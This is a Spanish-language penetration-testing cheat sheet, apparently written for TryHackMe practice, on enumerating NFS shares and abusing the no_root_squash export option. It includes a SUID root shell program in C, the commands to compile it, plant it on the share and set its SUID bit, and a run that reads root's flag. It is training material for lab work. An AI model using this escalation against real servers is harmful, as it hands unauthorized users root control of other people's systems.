# NFS — enumeración y escalada `no_root_squash`

Montar shares, leer `/etc/exports` y explotar `no_root_squash` para crear binarios SUID root.

## 1. Enumeración

```bash
# Desde el atacante — lista los shares exportados (sin credenciales)
showmount -e <IP>
showmount -a

# Desde la víctima — legible por cualquier usuario local
cat /etc/exports
grep -v "^#" /etc/exports | grep -v "^$"

# Puerto NFS
nmap -sV -p 111,2049 <IP>
rpcinfo -p <IP>
```

### Opciones importantes de `/etc/exports`

| Opción | Efecto |
| --- | --- |
| `no_root_squash` | **Peligroso.** El `root` del cliente sigue siendo `root` en el servidor → puede crear SUID root |
| `root_squash` (default) | Convierte al root del cliente en `nfsnobody` y quita el SUID |
| `all_squash` | Todo el mundo pasa a `nfsnobody` |
| `rw` / `ro` | Escritura / solo lectura |
| `insecure` | Acepta clientes desde puertos >1024 |
| `*` en el host | Cualquier host puede montar (restringir por IP) |
| `no_subtree_check` | Menos validación del path (más permisivo) |

## 2. Montar un share

```bash
# Requiere sudo local
sudo mkdir -p /mnt/nfs
sudo mount -t nfs -o vers=3,nolock <IP>:/ruta/share /mnt/nfs

# Si falla, probar sin -o o con vers=4
sudo mount <IP>:/ruta/share /mnt/nfs

# Listar lo montado y desmontar
mount | grep nfs
sudo umount /mnt/nfs
```

> Sin `nolock` puede colgarse el mount. Sin permisos de `sudo` local no se puede montar.

## 3. Escalada con `no_root_squash`

**1. Montar:**

```bash
sudo mount -t nfs -o vers=3,nolock <IP>:/share /mnt/nfs
```

**2. Binario SUID:**

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main(int argc, char **argv) {
    setuid(0);
    setgid(0);
    if (argc > 1) execv("/bin/sh", argv);
    system("/bin/sh");
    return 0;
}
```

**3. Compilar y subir:**

```bash
# ¡-static obligatorio si el glibc del atacante es más nuevo que el de la víctima!
gcc -static -o shell nfs.c

sudo cp nfs.c /mnt/nfs/nfs.c
sudo cp shell  /mnt/nfs/nfs
sudo chmod 4755 /mnt/nfs/nfs /mnt/nfs/nfs.c
```

**4. Ejecutar en la víctima:**

```bash
ls -la /share/nfs        # -rwsr-xr-x root root
/share/nfs -c "id; cat /root/flag.txt"
# uid=0(root) gid=0(root)
```

**5. Limpieza:**

```bash
sudo rm -f /mnt/nfs/nfs /mnt/nfs/nfs.c
sudo umount /mnt/nfs
```

## 4. Errores frecuentes

| Error | Causa y solución |
| --- | --- |
| `GLIBC_2.34 not found` | Binario dinámico compilado en distro más nueva → **`gcc -static`** |
| `Is a directory` (ld) | El output `nfs` choca con el dir del mount → usar otro nombre (`nfsshell`) |
| `access denied by server` | El host no está en `/etc/exports` o falta `rw` |
| Mount se cuelga | Añadir `-o vers=3,nolock` |
| No tengo `sudo` local | No puedes montar → busca otra vía (o compila **en la víctima**: tiene `python3`/`perl`, casi nunca `gcc`) |
| SUID no funciona | Verificar `ls -la` en el servidor y que el FS no monte con `nosuid` |

## 5. Alternativas y extras

```bash
# Sin gcc en la víctima: subir binario estático por el share (no hace falta transferir
# por HTTP/SCP si el share ya está montado en ambos lados)

# Listar archivos del share sin montar
showmount -e <IP>

# Buscar flags desde la víctima tras escalar
find / -name "flag*" 2>/dev/null
```

Ejemplo real (**TryHackMe NFS**): 3 shares, **las 3 con `no_root_squash`** y `*`,
flag `THM-89384012`.
